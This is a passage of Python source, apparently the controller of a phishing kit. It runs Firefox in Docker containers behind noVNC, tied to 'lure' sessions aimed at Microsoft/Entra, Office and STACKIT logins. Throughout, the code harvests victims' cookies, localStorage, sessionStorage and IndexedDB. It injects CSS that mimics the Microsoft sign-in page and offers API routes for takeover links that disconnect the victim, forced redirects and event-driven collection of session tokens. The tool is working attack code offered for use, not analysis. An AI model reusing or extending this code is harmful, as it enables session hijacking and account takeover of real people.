    docker("exec", name, "mkdir", "-p", FF_PROFILE, check=False)
    _write_user_js(name)
    try:
        with open("/tmp/cf_target", "w") as f:
            f.write(target_url)
    except OSError:
        pass
    _set_landing(name, target_url)
    _started[name] = time.time()
    # start the browser once and let it finish binding the debug port, then let
    # the harness attach to it instead of racing with another cold start
    docker("exec", name, "sh", "-c",
           f"nohup env DISPLAY=:1 firefox -remote-allow-system-access --no-remote "
           f"--profile {FF_PROFILE} --remote-debugging-port=9222 {target_url} --kiosk "
           f"> /tmp/ff.log 2>&1 &")
    if not _wait_port(name, 130):
        log(f"browser did not expose its debug port for {name}")
    # TARGET_URL is used by ui.js when the victim disconnects / takes over.
    docker("exec", "--user", "root", name, "sh", "-c",
           f"sed -i 's#TARGET_URL#{target_url}#g' /usr/libexec/noVNCdim/app/ui.js")
    # dismiss the Firefox first-run welcome once it appears (harmless if absent)
    dismiss = (
        "for i in 1 2 3 4 5 6; do "
        "W=$(DISPLAY=:1 xdotool search --onlyvisible --class firefox 2>/dev/null | head -1); "
        "if [ -n \"$W\" ]; then "
        "DISPLAY=:1 xdotool windowactivate --sync $W 2>/dev/null; "
        "DISPLAY=:1 xdotool mousemove --sync 680 325 2>/dev/null; "
        "DISPLAY=:1 xdotool mousedown 1 2>/dev/null; DISPLAY=:1 xdotool mouseup 1 2>/dev/null; "
        "fi; sleep 5; done"
    )
    docker("exec", "-d", name, "sh", "-c", dismiss)
    _ensure_harness(name)
    # event-driven harvest: tell the controller when cookies/storage change
    try:
        docker("exec", name, "mkdir", "-p", "/opt")
        docker("cp", os.path.join(REPO_DIR, "vnc", "watcher.py"), f"{name}:/opt/watcher.py")
        docker("exec", "-d", name, "python3", "/opt/watcher.py")
    except Exception as e:
        log(f"watcher start failed for {name}: {e}")
    return _container_ip(name)


def _read_cookies(name):
    """Copy the newest cookie store (db + wal + shm) out and parse it.

    Firefox keeps recent writes in cookies.sqlite-wal until checkpoint, so the
    sidecar files must be copied too or the DB reads as empty.
    """
    # use the known profile dirs (a full `find /` is far too slow under qemu)
    docker("exec", name, "sh", "-c",
           "rm -rf /tmp/ck; mkdir -p /tmp/ck; "
           "p=$({ for b in /home/*/.config/mozilla/firefox /home/*/.mozilla/firefox "
           "/root/.config/mozilla/firefox /root/.mozilla/firefox; do "
           "for f in \"$b\"/*/cookies.sqlite; do [ -f \"$f\" ] && stat -c '%Y %n' \"$f\"; done; done; } "
           "| sort -nr | head -1 | cut -d' ' -f2-); "
           "[ -n \"$p\" ] && cp \"$p\"* /tmp/ck/ 2>/dev/null; true", check=False)
    hostdir = tempfile.mkdtemp()
    try:
        res = docker("cp", f"{name}:/tmp/ck/.", hostdir, check=False)
        db = os.path.join(hostdir, "cookies.sqlite")
        if res.returncode != 0 or not os.path.exists(db):
            return []
        cookies = []
        con = sqlite3.connect(db)
        try:
            con.text_factory = lambda b: b.decode(errors="ignore")
            cur = con.cursor()
            cur.execute("SELECT host, name, value, path, expiry, isSecure, isHttpOnly, sameSite FROM moz_cookies")
            for host, cname, value, path, expiry, secure, httponly, samesite in cur.fetchall():
                cookies.append({
                    "host": host, "name": cname, "value": value, "path": path,
                    "expiry": expiry, "secure": bool(secure), "httpOnly": bool(httponly),
                    "sameSite": samesite,
                })
        finally:
            con.close()
        return cookies
    finally:
        shutil.rmtree(hostdir, ignore_errors=True)


def _origin_host(name):
    # live origin dirs look like https+++portal.stackit.cloud; legacy
    # webappsstore scopes look like duolc.tikcats.latrop.:https:443
    try:
        if "://" in name:
            return name.split("://", 1)[1].replace("+", ":")
        if "+++" in name:
            return name.replace("+++", "://", 1).split("://", 1)[1].replace("+", ":")
        head = name.rsplit(":", 2)[0]
        if head.endswith("."):        # legacy scope: reversed host + "."
            return head[::-1].strip(".")
        return name
    except Exception:
        return name


def _b2s(b):
    if isinstance(b, str):
        return b
    if isinstance(b, (bytes, bytearray)):
        for enc in ("utf-8", "utf-16-le", "utf-16-be"):
            try:
                return bytes(b).decode(enc)
            except Exception:
                continue
        return bytes(b).decode("utf-8", "ignore")
    return b


def _collect_session_storage(node, out):
    """Walk a sessionstore JSON blob collecting sessionStorage per origin.

    The session store keeps per-entry `storage` maps of origin -> {sessionStorage: {...}}.
    """
    if isinstance(node, dict):
        for k, v in node.items():
            if k == "storage" and isinstance(v, dict):
                for origin, sm in v.items():
                    if isinstance(sm, dict) and isinstance(sm.get("sessionStorage"), dict):
                        out.setdefault(str(origin), {}).update(
                            {str(a): _b2s(b) for a, b in sm["sessionStorage"].items()})
            _collect_session_storage(v, out)
    elif isinstance(node, list):
        for v in node:
            _collect_session_storage(v, out)


_MARIONETTE_PROG = r"""
import os, json, socket, base64
script = base64.b64decode(os.environ["M_SCRIPT"]).decode()
args = json.loads(os.environ.get("M_ARGS", "[]"))
ctx = os.environ.get("M_CTX", "chrome")
s = socket.create_connection(("127.0.0.1", 2828), timeout=2)
s.settimeout(2)
def recv():
    buf = b""
    while b":" not in buf:
        buf += s.recv(1)
    n = int(buf[:-1]); d = b""
    while len(d) < n:
        d += s.recv(n - len(d))
    return json.loads(d)
def send(m):
    b = json.dumps(m).encode(); s.sendall(str(len(b)).encode() + b":"); s.sendall(b)
try:
    recv()
    send({"id": 0, "name": "WebDriver:NewSession", "parameters": {"capabilities": {}}})
    sid = None
    while True:
        m = recv()
        if m.get("id") == 0:
            sid = m.get("result", {}).get("sessionId"); break
    send({"id": 1, "name": "Marionette:SetContext", "parameters": {"value": ctx}})
    send({"id": 2, "name": "WebDriver:ExecuteScript",
          "parameters": {"script": script, "args": args, "sessionId": sid}})
    res = None
    while True:
        m = recv()
        if m.get("id") == 2:
            res = m; break
    send({"id": 3, "name": "WebDriver:DeleteSession", "parameters": {}})
    print(json.dumps(res))
finally:
    s.close()
"""


def _marionette(name, script, args=None, context="chrome"):
    """Run a script via Marionette by executing the client inside the container."""
    import base64 as _b64
    env = ["-e", "M_SCRIPT=" + _b64.b64encode(script.encode()).decode(),
           "-e", "M_ARGS=" + json.dumps(args or []),
           "-e", "M_CTX=" + context]
    res = docker("exec", *env, name, "python3", "-c", _MARIONETTE_PROG, check=False)
    if res.returncode != 0:
        raise RuntimeError("marionette exec failed")
    out = (res.stdout or "").strip().splitlines()
    if not out:
        raise RuntimeError("no marionette output")
    m = json.loads(out[-1])
    if m.get("error"):
        raise RuntimeError(str(m.get("error")))
    return m.get("result", {}).get("value")


_READ_TABS = """
var out = [];
for (const t of gBrowser.tabs) {
  try {
    var w = t.linkedBrowser.contentWindow;
    var o = {url: w.location.href, localStorage: {}, sessionStorage: {}};
    try { o.localStorage = Object.assign({}, w.localStorage); } catch (e) {}
    try { o.sessionStorage = Object.assign({}, w.sessionStorage); } catch (e) {}
    out.push(o);
  } catch (e) {}
}
return out;
"""

_OPEN_TABS = """
var ids = [];
for (const u of arguments[0]) {
  try { ids.push(gBrowser.addTab(u, {inBackground: true})); } catch (e) {}
}
window.__phish_ids = ids;
return ids.length;
"""

_CLOSE_TABS = """
try { for (const t of (window.__phish_ids || [])) { try { gBrowser.removeTab(t); } catch (e) {} } } catch (e) {}
window.__phish_ids = null;
return true;
"""


def _origin_host_to_url(host):
    return "https://" + host + "/"


def _live_storage(name, ip, origins):
    """Read live localStorage/sessionStorage. `origins` = hosts known from disk."""
    open_hosts = set()
    try:
        tabs = _marionette(name, _READ_TABS) or []
    except Exception:
        return None
    result = {}
    for t in tabs:
        url = t.get("url", "")
        host = url.split("://", 1)[-1].split("/", 1)[0]
        open_hosts.add(host)
        if t.get("localStorage") or t.get("sessionStorage"):
            result.setdefault(url, {})
            if t.get("localStorage"):
                result[url]["localStorage"] = t["localStorage"]
            if t.get("sessionStorage"):
                result[url]["sessionStorage"] = t["sessionStorage"]
    missing = [h for h in origins if h and h not in open_hosts]
    if missing:
        try:
            _marionette(name, _OPEN_TABS, args=[[_origin_host_to_url(h) for h in missing]])
            time.sleep(2)
            for t in (_marionette(name, _READ_TABS) or []):
                host = t.get("url", "").split("://", 1)[-1].split("/", 1)[0]
                if host in missing and (t.get("localStorage") or t.get("sessionStorage")):
                    result.setdefault(t["url"], {})
                    if t.get("localStorage"):
                        result[t["url"]]["localStorage"] = t["localStorage"]
                    if t.get("sessionStorage"):
                        result[t["url"]]["sessionStorage"] = t["sessionStorage"]
            _marionette(name, _CLOSE_TABS)
        except Exception:
            pass
    return result


INJECT_CSS = (
    "html,body{background:#fff !important;background-image:none !important;color:#1b1b1b !important}"
    "body *{color:#1b1b1b !important;background-image:none !important}"
    "html,body,body *{-webkit-text-fill-color:#1b1b1b !important;caret-color:#1b1b1b !important}"
    "input:-moz-autofill,input:-moz-autofill-preview{color:#1b1b1b !important;-webkit-text-fill-color:#1b1b1b !important}"
    "#background,.background,.ext-background,[class*=background]{background:#fff !important}"
    "input:not([type=submit]):not([type=button]),textarea,select{background:#fff !important;"
    "color:#1b1b1b !important;border-color:#8a8886 !important}"
    "input::placeholder{color:#605e5c !important}"
    "#idSIButton9,input[type=submit],button[type=submit]{background:#0067b8 !important;color:#fff !important;-webkit-text-fill-color:#fff !important}"
    "a{color:#0067b8 !important}"
    ".alert-error,#usernameError,#passwordError,.error-text{color:#a80000 !important}"
    "#lightbox,.outer,.inner{background:#fff !important}"
)

_CDP_PROG = r"""
import json
import websocket

out = {}
try:
    ws = websocket.create_connection("ws://127.0.0.1:9222/session",
                                     timeout=15, suppress_origin=True)
except Exception:
    print("{}"); raise SystemExit

_id = 0
def cmd(method, params):
    global _id
    _id += 1
    ws.send(json.dumps({"id": _id, "method": method, "params": params}))
    while True:
        m = json.loads(ws.recv())
        if m.get("id") == _id:
            return m

sid = None
try:
    r = cmd("session.new", {"capabilities": {}})
    if r.get("error") == "session not created":
        print("__MAXSESS__"); raise SystemExit
    sid = (r.get("result") or {}).get("sessionId")
    try:
        ws.sock.settimeout(12)
    except Exception:
        pass
    tree = cmd("browsingContext.getTree", {})
    cookies = []
    try:
        ck = cmd("storage.getCookies", {})
        for c in (ck.get("result") or {}).get("cookies", []):
            v = c.get("value")
            if isinstance(v, dict):
                v = v.get("value")
            cookies.append({"host": c.get("domain", ""), "name": c.get("name", ""),
                            "value": v or "", "path": c.get("path", "/"),
                            "expiry": c.get("expiry", 0), "secure": bool(c.get("secure")),
                            "httpOnly": bool(c.get("httpOnly")), "sameSite": c.get("sameSite")})
    except Exception:
        pass
    for c in (tree.get("result") or {}).get("contexts", []):
        url, ctx = c.get("url", ""), c.get("context")
        if not ctx:
            continue
        host = url.split("://", 1)[-1].split("/", 1)[0]
        if not any(x in host for x in ("stackit", "microsoft", "office", "live.com",
                                       "172.31.")):
            out[url] = {}
            continue
        try:
            cmd("script.evaluate", {
                "expression": "(function(){if(document.getElementById('cf-fix'))return;var s=document.createElement('style');s.id='cf-fix';s.textContent='__CFCSS__';document.documentElement.appendChild(s);})()",
                "target": {"context": ctx}, "awaitPromise": False})
            r = cmd("script.evaluate", {
                "expression": "(function(){function d(s){var o={};for(var i=0;i<s.length;i++){var k=s.key(i);o[k]=s.getItem(k);}return o;}return JSON.stringify({ls:d(localStorage),ss:d(sessionStorage)});})()",
                "target": {"context": ctx}, "awaitPromise": False})
            v = ((r.get("result") or {}).get("result") or {}).get("value")
            if v:
                out[url] = json.loads(v)
        except Exception:
            pass
finally:
    try:
        if sid:
            cmd("session.end", {"sessionId": sid})
    except Exception:
        pass
    try:
        ws.close()
    except Exception:
        pass
print(json.dumps({"tabs": out, "cookies": cookies}))
""".replace("__CFCSS__", INJECT_CSS)


def _cdp_lock(name):
    with _cdp_locks_guard:
        return _cdp_locks.setdefault(name, threading.Lock())


def _kill_firefox(name):
    docker("exec", name, "sh", "-c",
           "pkill -9 -x firefox-bin; pkill -9 -x firefox; "
           "for i in $(seq 1 40); do pgrep -f '/usr/lib/firefox/firefox' >/dev/null || break; sleep 0.5; done",
           check=False)


def _restart_firefox(name, target):
    """Hard restart the browser, keeping the profile (cookies survive)."""
    _ensure_harness(name)
    _set_landing(name, target)
    _kill_firefox(name)
    docker("exec", "-d", name, "env", "DISPLAY=:1", "firefox", "-remote-allow-system-access",
           "--no-remote", "--profile", FF_PROFILE, "--remote-debugging-port=9222", target, "--kiosk")
    _wait_port(name, 130)
    docker("exec", name, "python3", "-c",
           "import socket,time\n"
           "for _ in range(60):\n"
           "    try:\n"
           "        socket.create_connection(('127.0.0.1',9222),1).close(); break\n"
           "    except OSError:\n"
           "        time.sleep(0.5)\n", check=False, timeout=40)
    _started[name] = time.time()
    _cdp_fails[name] = 0
    _ensure_harness(name)


def _has_harness(name):
    return docker("exec", name, "pgrep", "-f", "/opt/harness.py",
                  check=False).returncode == 0


def _cdp(name, target=None):
    """Read live localStorage/sessionStorage from open tabs via the harness."""
    with _cdp_lock(name):
        res = docker("exec", name, "python3", "-c", HARNESS_STATE,
                     check=False, timeout=30)
        out = (res.stdout or "").strip().splitlines()
        if out:
            try:
                data = json.loads(out[-1])
            except Exception:
                data = None
            if data:
                if data.get("notready"):
                    return None
                _cdp_fails[name] = 0
                return data
    # no harness: start one and let the next call use it (avoids competing sessions)
    _ensure_harness(name)
    return None
    import base64 as _b64
    for attempt in (1, 2):
        with _cdp_lock(name):
            res = docker("exec", name, "python3", "-c", _CDP_PROG, check=False, timeout=45)
            out = (res.stdout or "").strip().splitlines()
            if out and out[-1].strip() == "__MAXSESS__":
                log(f"CDP session limit hit in {name}; restarting remote agent")
                _cdp_fails[name] = 0
                if attempt == 1:
                    _restart_firefox(name, target or "about:blank")
                    continue
                return None
            if out:
                try:
                    result = json.loads(out[-1])
                    _cdp_fails[name] = 0
                    return result
                except Exception:
                    pass
            # empty/timeout: tolerate a few, then recover
            fails = _cdp_fails.get(name, 0) + 1
            _cdp_fails[name] = fails
            young = time.time() - _started.get(name, 0) < 45
            if fails >= 3 and attempt == 1 and not young:
                log(f"CDP unresponsive in {name} ({fails}x); restarting remote agent")
                _cdp_fails[name] = 0
                _restart_firefox(name, target or "about:blank")
                continue
            return None
    return None


def _read_storage(name, target=None, force=False):
    """Best-effort copy+parse of localStorage / sessionStorage for relevant origins."""
    docker("exec", name, "sh", "-c",
           "rm -rf /tmp/st; mkdir -p /tmp/st/storage; "
           "P=$(for b in /home/*/.config/mozilla/firefox /home/*/.mozilla/firefox "
           "/root/.config/mozilla/firefox /root/.mozilla/firefox; do "
           "for f in \"$b\"/*/cookies.sqlite; do [ -f \"$f\" ] && stat -c '%Y %n' \"$f\"; done; done "
           "| sort -nr | head -1 | cut -d' ' -f2-); "
           "[ -z \"$P\" ] && exit 0; P=$(dirname \"$P\"); "
           "for d in \"$P\"/storage/default/*; do b=$(basename \"$d\" 2>/dev/null); "
           "case \"$b\" in *stackit*|*microsoft*|*office*|*live.com*) cp -r \"$d\" /tmp/st/storage/ 2>/dev/null;; esac; done; "
           "cp \"$P\"/webappsstore.sqlite /tmp/st/ 2>/dev/null; "
           "cp \"$P\"/sessionstore-backups/recovery.jsonlz4 /tmp/st/ 2>/dev/null; true", check=False)
    hostdir = tempfile.mkdtemp()
    result = {}
    try:
        if docker("cp", f"{name}:/tmp/st/.", hostdir, check=False).returncode != 0:
            return {}
        # modern localStorage + IndexedDB per origin
        sdir = os.path.join(hostdir, "storage")
        if os.path.isdir(sdir):
            for origin_dir in os.listdir(sdir):
                origin = _origin_host(origin_dir)
                lsdir = os.path.join(sdir, origin_dir, "ls")
                if os.path.isdir(lsdir):
                    for fn in os.listdir(lsdir):
                        if not fn.endswith(".sqlite"):
                            continue
                        try:
                            con = sqlite3.connect(os.path.join(lsdir, fn))
                            con.text_factory = lambda b: b.decode(errors="ignore")
                            rows = con.execute("SELECT key, value FROM data").fetchall()
                            con.close()
                            if rows:
                                result.setdefault(origin, {}).setdefault("localStorage", {}).update(
                                    {str(k): _b2s(v) for k, v in rows})
                        except Exception:
                            pass
                idb = os.path.join(sdir, origin_dir, "idb")
                if os.path.isdir(idb):
                    dump = []
                    for fn in os.listdir(idb):
                        if not fn.endswith(".sqlite"):
                            continue
                        try:
                            con2 = sqlite3.connect(os.path.join(idb, fn))
                            con2.text_factory = lambda b: b.decode(errors="ignore")
                            tabs = [r[0] for r in con2.execute(
                                "SELECT name FROM sqlite_master WHERE type='table'")]
                            tables = {}
                            for t in tabs:
                                try:
                                    tables[t] = [[_b2s(c) for c in row] for row in
                                                 con2.execute(f'SELECT * FROM "{t}" LIMIT 200')]
                                except Exception:
                                    pass
                            con2.close()
                            dump.append({"file": fn, "tables": tables})
                        except Exception:
                            continue
                    if dump:
                        result.setdefault(origin, {})["indexedDB"] = dump
        # legacy localStorage
        legacy = os.path.join(hostdir, "webappsstore.sqlite")
        if os.path.exists(legacy):
            try:
                con = sqlite3.connect(legacy)
                con.text_factory = lambda b: b.decode(errors="ignore")
                for tbl in ("webappsstore2", "moz_webappsstore"):
                    try:
                        rows = con.execute(f"SELECT scope, key, value FROM {tbl}").fetchall()
                    except Exception:
                        continue
                    for scope, k, v in rows:
                        result.setdefault(_origin_host(str(scope)), {})["localStorage"] = {str(k): _b2s(v)}
            except Exception:
                pass
        # sessionStorage from the recovery store
        rec = os.path.join(hostdir, "recovery.jsonlz4")
        if os.path.exists(rec):
            try:
                import json as _json
                import lz4.block
                raw = open(rec, "rb").read()[8:]
                data = _json.loads(lz4.block.decompress(raw))
                found = {}
                _collect_session_storage(data, found)
                for origin, kv in found.items():
                    if any(x in origin for x in ("stackit", "microsoft", "office", "live.com")):
                        result.setdefault(_origin_host(origin), {})["sessionStorage"] = kv
            except Exception:
                pass
        # live values via CDP (overrides possibly-stale disk copies); throttled
        try:
            live = None
            if force or time.time() - _last_live.get(name, 0) >= 10:
                _last_live[name] = time.time()
                live = _cdp(name, target)
            if live:
                for url, kv in (live.get("tabs") or {}).items():
                    host = url.split("://", 1)[-1].split("/", 1)[0]
                    slot = result.setdefault(host, {})
                    if kv.get("ls"):
                        slot.setdefault("localStorage", {}).update(kv["ls"])
                    if kv.get("ss"):
                        slot.setdefault("sessionStorage", {}).update(kv["ss"])
        except Exception:
            pass
        return result
    finally:
        shutil.rmtree(hostdir, ignore_errors=True)


def _group_cookies(cookies):
    groups = {"entra": [], "stackit": [], "other": []}
    for c in cookies:
        h = c["host"].lower()
        if "stackit.cloud" in h:
            groups["stackit"].append(c)
        elif "microsoftonline.com" in h or "microsoft.com" in h or "live.com" in h or "windows.net" in h:
            groups["entra"].append(c)
        else:
            groups["other"].append(c)
    return groups


# ---------------------------------------------------------------------------
# API
# ---------------------------------------------------------------------------

@app.route("/s/<slug>")
def session_page(slug):
    state = _load_state()
    s = next((x for x in state["sessions"].values()
              if x.get("slug") == slug and x.get("status") != "released"), None)
    if not s:
        return "unknown session", 404
    url = _clean_url(s.get("force_redirect_url"))
    if url:
        return redirect(url, code=302)
    return _render_iframe(slug, s["pw"])


@app.route("/api/sessions/<session_id>/force-redirect", methods=["POST"])
@require_api_key
def set_force_redirect(session_id):
    s = _load_state()["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    url = _clean_url((request.get_json(silent=True) or {}).get("url", ""))
    with _lock:
        state = _load_state()
        target = state["sessions"].get(session_id)
        if not target:
            return jsonify({"error": "not found"}), 404
        target["force_redirect_url"] = url
        _save_state(state)
    return jsonify({"success": True, "url": url})


@app.route("/t/<token>")
def takeover(token):
    state = _load_state()
    s = next((x for x in state["sessions"].values()
              if x.get("takeover_token") == token and x.get("status") != "released"), None)
    if not s:
        return "unknown takeover link", 404
    ensure_proxy()
    if not _container_running(s["name"]):
        _evict_if_needed(state, s["name"])
        s["ip"] = _resume_container(s, s["target"])
        _save_state(state)
    _install_session_routing(s)
    _do_disconnect(s)
    return _render_takeover(s)


@app.route("/healthz")
def healthz():
    return jsonify({"status": "ok", "domain": DOMAIN})


def _touch(s):
    s["last_seen"] = datetime.now(timezone.utc).isoformat()


def _upgrade_assets(s):
    """Refresh profile CSS/prefs for containers created before the current version."""
    if s.get("assets_version") == ASSETS_VERSION:
        return False
    try:
        _write_user_js(s["name"])
        done = docker("exec", s["name"], "sh", "-c",
                      'for f in /home/*/.config/mozilla/firefox/*/user.js; do '
                      'grep -q \'content-override", 1\' "$f" || exit 1; '
                      '[ -f "$(dirname "$f")/chrome/userContent.css" ] || exit 1; done',
                      check=False).returncode == 0
        if not done:
            _restart_firefox(s["name"], s.get("target") or "about:blank")
    except Exception as e:
        log(f"asset upgrade failed for {s['name']}: {e}")
        return False
    s["assets_version"] = ASSETS_VERSION
    return True


def _evict_if_needed(state, exclude):
    """Stop the least-recently-used running sessions to stay under MAX_RUNNING."""
    running = [x for x in state["sessions"].values()
               if x.get("status") == "active" and x["name"] != exclude
               and _container_running(x["name"])]
    over = len(running) - (MAX_RUNNING - 1)
    if over <= 0:
        return
    running.sort(key=lambda x: x.get("last_seen") or x.get("created") or "")
    for victim in running[:over]:
        docker("stop", victim["name"], check=False, timeout=30)
        log(f"evicted idle session {victim['session_id']} ({victim['name']})")


def _resume_container(s, target):
    """Restart a stopped container without losing its profile/cookies."""
    docker("start", s["name"])
    time.sleep(3)
    _write_user_js(s["name"])
    docker("exec", s["name"], "mkdir", "-p", "/opt", check=False)
    docker("exec", s["name"], "mkdir", "-p", FF_PROFILE, check=False)
    docker("cp", os.path.join(REPO_DIR, "vnc", "watcher.py"), f"{s['name']}:/opt/watcher.py")
    docker("exec", "-d", s["name"], "python3", "/opt/watcher.py")
    _started[s["name"]] = time.time()
    _set_landing(s["name"], target)
    _ensure_harness(s["name"])
    docker("exec", "-d", s["name"], "env", "DISPLAY=:1", "firefox", "-remote-allow-system-access",
           "--no-remote", "--profile", FF_PROFILE, "--remote-debugging-port=9222", target, "--kiosk")
    _wait_port(s["name"], 130)
    return _container_ip(s["name"])


@app.route("/api/sessions", methods=["POST"])
@require_api_key
def create_session():
    data = request.get_json(silent=True) or {}
    lure_id = (data.get("lure_id") or "").strip()
    target = (data.get("target") or "").strip()
    tabs = str(data.get("tabs_for_admin", "")).lower() in ("1", "true", "yes", "on")
    takeover_redirect = (data.get("takeover_redirect") or "").strip()
    force_redirect_url = (data.get("force_redirect_url") or "").strip()
    if not lure_id:
        return jsonify({"error": "lure_id required"}), 400
    if not target:
        return jsonify({"error": "target required"}), 400

    with _lock:
        state = _load_state()
        ensure_images()
        ensure_proxy()

        # idempotent per lure
        for s in state["sessions"].values():
            if s["lure_id"] == lure_id and s["status"] != "released":
                if _container_running(s["name"]):
                    if force_redirect_url:
                        s["force_redirect_url"] = force_redirect_url
                    if tabs and not s.get("takeover_token"):
                        s["takeover_token"] = str(uuid.uuid4())
                    s["tabs_for_admin"] = s.get("tabs_for_admin") or tabs
                    _touch(s)
                    _save_state(state)
                    return jsonify(_public_session(s)), 200
                # container died (e.g. controller restart): recreate with same slug/pw
                log(f"reviving dead container for session {s['session_id']}")
                token = s.get("token") or secrets.token_hex(16)
                s["token"] = token
                if tabs:
                    s["tabs_for_admin"] = True
                if s.get("tabs_for_admin") and not s.get("takeover_token"):
                    s["takeover_token"] = str(uuid.uuid4())
                _evict_if_needed(state, s["name"])
                try:
                    if docker("inspect", s["name"], check=False).returncode == 0:
                        s["ip"] = _resume_container(s, target)
                    else:
                        s["ip"] = _start_container(s["name"], s["pw"], target,
                                                    s["session_id"], token)
                    s["status"] = "active"
                    s["assets_version"] = ASSETS_VERSION
                    _touch(s)
                    _save_state(state)
                    _stagger(s["session_id"])
                    _install_session_routing(s)
                except Exception as e:
                    return jsonify({"error": f"failed to restart container: {e}"}), 500
                return jsonify(_public_session(s)), 201

        session_id = secrets.token_hex(8)
        slug = secrets.token_hex(6)
        pw = secrets.token_hex(16)
        token = secrets.token_hex(16)
        name = f"vnc-{slug}"
        _evict_if_needed(state, name)
        try:
            ip = _start_container(name, pw, target, session_id, token)
        except Exception as e:
            docker("rm", "-f", name, check=False)
            return jsonify({"error": f"failed to start container: {e}"}), 500

        session = {
            "session_id": session_id, "slug": slug, "pw": pw, "name": name,
            "lure_id": lure_id, "target": target, "ip": ip,
            "created": datetime.now(timezone.utc).isoformat(), "status": "active",
            "token": token, "assets_version": ASSETS_VERSION,
            "tabs_for_admin": tabs, "takeover_redirect": takeover_redirect,
            "force_redirect_url": force_redirect_url,
            "takeover_token": str(uuid.uuid4()) if tabs else "",
            "last_seen": datetime.now(timezone.utc).isoformat(),
        }
        state["sessions"][session_id] = session
        _save_state(state)
        _stagger(session_id)
        _install_session_routing(session)
        log(f"session {session_id} created for lure {lure_id}")
        return jsonify(_public_session(session)), 201


@app.route("/api/sessions", methods=["GET"])
@require_api_key
def list_sessions():
    state = _load_state()
    out = []
    for s in state["sessions"].values():
        item = _public_session(s)
        if s["status"] == "active":
            cached = _cache_get(s["session_id"], "cookies", CACHE_TTL)
            groups = (cached or {}).get("groups") or {}
            item["counts"] = {k: len(v) for k, v in groups.items()}
        out.append(item)
    return jsonify({"sessions": out})


@app.route("/api/sessions/<session_id>", methods=["GET"])
@require_api_key
def get_session(session_id):
    state = _load_state()
    s = state["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    _touch(s)
    if s.get("running") is None:
        s["running"] = _container_running(s["name"])
    if s.get("status") == "active":
        if s.get("tabs_for_admin") is None:
            s["tabs_for_admin"] = True
        if s.get("tabs_for_admin") and not s.get("takeover_token"):
            s["takeover_token"] = str(uuid.uuid4())
    if s.get("status") == "active" and s.get("running"):
        _upgrade_assets(s)
    _save_state(state)
    return jsonify(_public_session(s))


@app.route("/api/sessions/<session_id>/cookies", methods=["GET"])
@require_api_key
def get_cookies(session_id):
    s = _load_state()["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    data = _cached(s, "cookies")
    cookies = data.get("cookies", [])
    groups = data.get("groups", {})
    return jsonify({
        "session_id": session_id,
        "lure_id": s["lure_id"],
        "cookies": cookies,
        "groups": groups,
        "counts": {k: len(v) for k, v in groups.items()},
    })


@app.route("/api/sessions/<session_id>/storage", methods=["GET"])
@require_api_key
def get_storage(session_id):
    s = _load_state()["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    if request.args.get("fresh"):
        try:
            _collect(s, "storage", force=True)
        except Exception as e:
            log(f"fresh storage failed: {e}")
    cached = _cached(s, "storage")
    data = cached.get("storage", {})
    groups = cached.get("groups", {})
    return jsonify({"session_id": session_id, "storage": data, "groups": groups,
                    "counts": {k: len(v) for k, v in groups.items()}})


@app.route("/api/sessions/<session_id>/urls", methods=["GET"])
@require_api_key
def get_urls(session_id):
    s = _load_state()["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    if request.args.get("cached"):
        return jsonify({"urls": (_cache_get(session_id, "urls", 3600) or {}).get("urls", [])})
    return jsonify({"urls": _cached(s, "urls").get("urls", [])})


@app.route("/api/sessions/<session_id>/event", methods=["POST"])
def session_event(session_id):
    """Durable completion observation from the in-container harness."""
    s = _load_state()["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    if not hmac.compare_digest(request.headers.get("X-Session-Token", ""),
                               s.get("token", "")):
        return jsonify({"error": "forbidden"}), 403
    data = request.get_json(silent=True) or {}
    ev = {"kind": data.get("kind", ""), "group": data.get("group", ""),
          "keys": data.get("keys", []), "url": data.get("url", ""),
          "ts": data.get("ts") or time.time()}
    with _cache_lock:
        _cache().execute(
            "INSERT INTO events(session_id,kind,grp,keys,url,ts) VALUES(?,?,?,?,?,?)",
            (session_id, ev["kind"], ev["group"], json.dumps(ev["keys"]),
             ev["url"], ev["ts"]))
        _cache().commit()
    _last_live[s["name"]] = 0
    try:
        _collect(s, "storage", force=True)
    except Exception as e:
        log(f"event collect failed: {e}")
    return jsonify({"ok": True}), 202


@app.route("/api/sessions/<session_id>/events", methods=["GET"])
@require_api_key
def session_events(session_id):
    group = request.args.get("group", "")
    with _cache_lock:
        rows = _cache().execute(
            "SELECT id,kind,grp,keys,url,ts FROM events "
            "WHERE session_id=? AND consumed=0 AND (?='' OR grp=?) ORDER BY id",
            (session_id, group, group)).fetchall()
    return jsonify({"events": [
        {"id": r["id"], "kind": r["kind"], "group": r["grp"],
         "keys": json.loads(r["keys"] or "[]"), "url": r["url"], "ts": r["ts"]}
        for r in rows]})


@app.route("/api/sessions/<session_id>/events/consume", methods=["POST"])
@require_api_key
def session_events_consume(session_id):
    ids = (request.get_json(silent=True) or {}).get("ids") or []
    if ids:
        with _cache_lock:
            q = ",".join("?" for _ in ids)
            _cache().execute(
                f"UPDATE events SET consumed=1 WHERE session_id=? AND id IN ({q})",
                (session_id, *ids))
            _cache().commit()
    return jsonify({"ok": True})


@app.route("/api/sessions/<session_id>/changed", methods=["POST"])
def session_changed(session_id):
    """Called by the in-container watcher when the profile changed."""
    s = _load_state()["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    if not hmac.compare_digest(request.headers.get("X-Session-Token", ""),
                               s.get("token", "")):
        return jsonify({"error": "forbidden"}), 403
    # activity during login protects the session from LRU eviction (throttled)
    age = 1e9
    try:
        age = time.time() - datetime.fromisoformat(s["last_seen"]).timestamp()
    except Exception:
        pass
    if age > 20:
        state = _load_state()
        target_s = state["sessions"].get(session_id)
        if target_s:
            _touch(target_s)
            _save_state(state)
    kinds = (request.get_json(silent=True) or {}).get("kinds") or ["cookies", "storage"]
    for k in kinds:
        if k in _KIND_INTERVAL:
            _collect(s, k, force=True)
    return jsonify({"ok": True}), 202


@app.route("/api/sessions/<session_id>/navigate", methods=["POST"])
@require_api_key
def navigate_session(session_id):
    """Move tabs on a given host to a URL (used to leave the login page)."""
    s = _load_state()["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    data = request.get_json(silent=True) or {}
    url, host = data.get("url", ""), data.get("host", "")
    if not url.startswith("http"):
